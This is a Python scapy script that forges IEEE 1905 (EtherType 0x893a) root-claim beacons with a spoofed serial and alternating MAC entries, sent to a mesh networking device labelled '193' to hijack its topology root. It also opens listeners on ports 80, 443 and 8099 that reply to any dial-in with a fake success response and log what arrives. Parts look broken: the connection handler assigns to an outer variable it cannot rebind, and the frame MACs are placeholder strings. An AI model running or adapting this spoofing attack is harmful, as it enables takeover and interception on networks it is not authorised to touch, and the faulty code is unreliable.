"""Armed PC-as-root window (193 cabled into PC I219-V, 18.x).
 - listeners on 80/443/8099 (0.0.0.0 -> covers 192.168.18.3 too) logging any dial-in
 - BSGS root-claim 89-3A blast on Ethernet 4: 2/s, 6 min
   (root-claim serial ALCLB2PC0001; PC table-entry MAC alternates MAC_29 /
    MAC_22 to match either 193 table entry)
 - sniff on Ethernet 4 logging: our delivery count, 193's beacon root-claim serial,
   any 0x0007/0x0008/0x0000 types from 193
Log: pc_root_armed.log
"""
import os, sys, socket, threading, time, datetime
os.environ.setdefault("ProgramFiles", r"C:\Program Files")
np = r"C:\Program Files\Npcap\W64"
if np not in os.environ.get("PATH", ""):
    os.environ["PATH"] = np + ";" + os.environ.get("PATH", "")
sys.path.insert(0, os.getcwd())
from scapy.all import conf, sendp, sniff, Ether, Raw

LOG = open(os.path.join(os.getcwd(), "pc_root_armed.log"), "w", buffering=1)
def log(m):
    line = datetime.datetime.now().strftime("%H:%M:%S") + " " + m
    print(line); LOG.write(line + "\n")

# ---- listeners ----
for port in (80, 443, 8099):
    def serve(p):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind(("0.0.0.0", p)); s.listen(5)
        log("LISTENING tcp %d" % p)
        while True:
            try:
                c, addr = s.accept()
            except Exception:
                return
            t0 = time.time(); buf = b""
            c.settimeout(3.0)
            def rl(conn, a, p2):
                try:
                    while time.time() - t0 < 120:
                        try:
                            d = conn.recv(4096)
                        except socket.timeout:
                            continue
                        if not d: break
                        buf += d
                        log("  TCP%d rx from %s (%d total): %s" % (p2, a[0], len(buf), d[:160]))
                        if len(buf) > 300000: break
                        try:
                            conn.sendall(b'{"result":0,"reason":0}')
                        except Exception:
                            break
                except Exception as e:
                    log("  TCP%d end from %s: %s" % (p2, a[0], str(e)[:60]))
            threading.Thread(target=rl, args=(c, addr, port), daemon=True).start()
    threading.Thread(target=serve, args=(port,), daemon=True).start()

# ---- blast + wire capture on Ethernet 4 ----
base = bytearray(bytes.fromhex(
    "00000004551900c00b0036e030050100"
    "304418a98601030c414c434c4232423238323832"
    "010c414c434c4232413535393334"
    "000c414c434c4232504330303031"
    "00010006b28fa9fa8261000000"))
assert len(base) == 77
base[24:36] = b"ALCLB2PC0001"
base[50]   = 0x01
base[68:74] = bytes.fromhex("e454e86a410e")
MACS = [bytes.fromhex("e454e86a410e"), bytes.fromhex("bcfd0c4f241e")]
L2SRC = "MAC_29"

names = list(conf.ifaces.keys())
pick = next((n for n in names if str(getattr(conf.ifaces[n], "name", "")) == "Ethernet 4"), None)
if not pick:
    pick = next((n for n in names if str(getattr(conf.ifaces[n], "ip", "")).startswith("192.168.18")), None)
log("blast iface: %s" % pick)
if not pick:
    sys.exit(1)

wire = {"pkts": []}
def cap():
    wire["pkts"] = sniff(iface=pick, timeout=372, store=True)
ct = threading.Thread(target=cap); ct.start()

t_end = time.time() + 360
i = 0
while time.time() < t_end:
    mac = MACS[i % 2]
    base[68:74] = mac
    pkt = Ether(dst="MAC_03", src=L2SRC, type=0x893a) / Raw(load=bytes(base))
    sendp(pkt, iface=pick, verbose=0)
    i += 1
    time.sleep(0.5)
log("blast finished: %d beacons sent" % i)
ct.join()

pkts = wire["pkts"]
ours = 0; their = []
types = {}
for p in pkts:
    raw = bytes(p)
    if len(raw) < 14:
        continue
    if int.from_bytes(raw[12:14], "big") != 0x893a:
        continue
    src = raw[6:12]
    if src == bytes.fromhex("e454e86a410e"):
        ours += 1
    elif src == bytes.fromhex("ac8fa9fa8261"):
        body = raw[14:]
        mtype = int.from_bytes(body[2:4], "big") if len(body) > 4 else 0
        types[mtype] = types.get(mtype, 0) + 1
        if len(body) == 77:
            their.append(body)
log("captured 893a total; OUR delivery on wire: %d" % ours)
log("193 1905/BSGS types: %s" % {("0x%04x" % k): v for k, v in sorted(types.items())})
for b2 in their[-6:]:
    root_serial = b2[24:36]
    log("193 beacon: root-claim=%s | PC-entry-present=%s | entry-status=%s | entryMAC=%s" %
        (root_serial.decode(errors="replace"), b"ALCLB2PC0001" in b2[48:64],
         ("0x%02x" % b2[50]) if b"ALCLB2PC0001" in b2[48:64] else "?",
         b2[68:74].hex() if len(b2) > 74 else "?"))
    log("   hex: " + b2.hex(" "))
log("DONE")

